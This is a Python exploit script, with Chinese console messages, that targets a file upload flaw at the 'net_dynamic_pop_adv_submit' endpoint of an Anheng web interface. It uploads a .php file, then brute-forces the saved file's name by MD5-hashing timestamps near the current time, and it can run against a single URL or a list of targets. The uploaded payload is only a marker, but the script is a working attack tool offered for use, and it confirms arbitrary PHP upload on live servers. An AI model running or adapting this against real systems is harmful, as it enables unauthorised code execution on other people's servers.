import requests
import hashlib
import time
import argparse
from urllib.parse import urljoin
import ssl

# Disable SSL certificate warnings
ssl._create_default_https_context = ssl._create_unverified_context
requests.packages.urllib3.disable_warnings(requests.packages.urllib3.exceptions.InsecureRequestWarning)


def read_file(file_path):
    """
    Reads a file and returns the list of URLs contained within.
    """
    with open(file_path, 'r') as file:
        urls = file.read().splitlines()
    return urls


def check(url):
    """
    Checks the given URL for the 'net_dynamic_pop_adv_submit' file upload vulnerability.
    """
    url = url.rstrip("/")
    target = urljoin(url, "/webui/?g=net_dynamic_pop_adv_submit")

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36",
        "Connection": "close",
        "Content-Length": "203",
        "Accept-Encoding": "gzip",
        "Content-Type": "multipart/form-data; boundary=qqobiandqgawlxodfiisporjwravxtvd"
    }

    data = """--qqobiandqgawlxodfiisporjwravxtvd
Content-Disposition: form-data; name="filename"; filename="9B9Ccd.php"
Content-Type: text/plain

2ZqGNnsjzzU2GBBPyd8AIA7QlDq
--qqobiandqgawlxodfiisporjwravxtvd--"""

    try:
        response = requests.post(target, headers=headers, data=data, verify=False, timeout=3)

        if response.status_code != 200 or 'g=net_dynamic_pop_adv' not in response.text:
            print(f"\033[31m未找到:{url}: 不存在安恒net_dynamic_pop_adv_submit文件上传漏洞\033[0m")
            return True
        else:
            print(f"\033[31m{url}地址存在安恒net_dynamic_pop_adv_submit文件上传漏洞，开始爆破\033[0m")

        current_unix_timestamp_ms = int(time.time())

        # First round of attack
        for i in range(1, 20):
            current_unix_timestamp_ms1 = (current_unix_timestamp_ms - 5) + i
            timestamp_str = str(current_unix_timestamp_ms1)
            md5_result = hashlib.md5(timestamp_str.encode('utf-8')).hexdigest()

            print(f"第一次破解（北京时间）：当前地址 {url} UNIX时间戳（毫秒级）: {current_unix_timestamp_ms1}")
            print(f"第一次破解（北京时间）：MD5加密结果: {md5_result}")

            target1 = urljoin(url, f"/adv/image/{md5_result}.php")
            response1 = requests.get(target1, headers=headers, verify=False, timeout=5)

            if response1.status_code == 200 and '2ZqGNnsjzz' in response1.text:
                print(f"\033[31mDiscovered:{url}/adv/image/{md5_result}.php: 存在文件上传漏洞\033[0m")
                return True

        # Second round of attack (10 minutes later)
        for i in range(1, 20):
            current_unix_timestamp_ms2 = (current_unix_timestamp_ms + 600) + i
            timestamp_str = str(current_unix_timestamp_ms2)
            md5_result = hashlib.md5(timestamp_str.encode('utf-8')).hexdigest()

            print(f"第二次破解（快10分钟）：当前地址 {url} UNIX时间戳（毫秒级）: {current_unix_timestamp_ms2}")
            print(f"第二次破解（快10分钟）：MD5加密结果: {md5_result}")

            target2 = urljoin(url, f"/adv/image/{md5_result}.php")
            response2 = requests.get(target2, headers=headers, verify=False, timeout=5)

            if response2.status_code == 200 and '2ZqGNnsjzz' in response2.text:
                print(f"\033[31mDiscovered爆破成功，找到上传文件:{url}/adv/image/{md5_result}.php: 存在文件上传漏洞\033[0m")
                return True

    except Exception as e:
        pass


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("-u", "--url", help="Single URL")
    parser.add_argument("-f", "--txt", help="File containing list of URLs")

    args = parser.parse_args()
    url = args.url
    txt = args.txt

    if url:
        check(url)
    elif txt:
        urls = read_file(txt)
        for url in urls:
            check(url)
    else:
        print("Please provide a URL or a file containing a list of URLs.")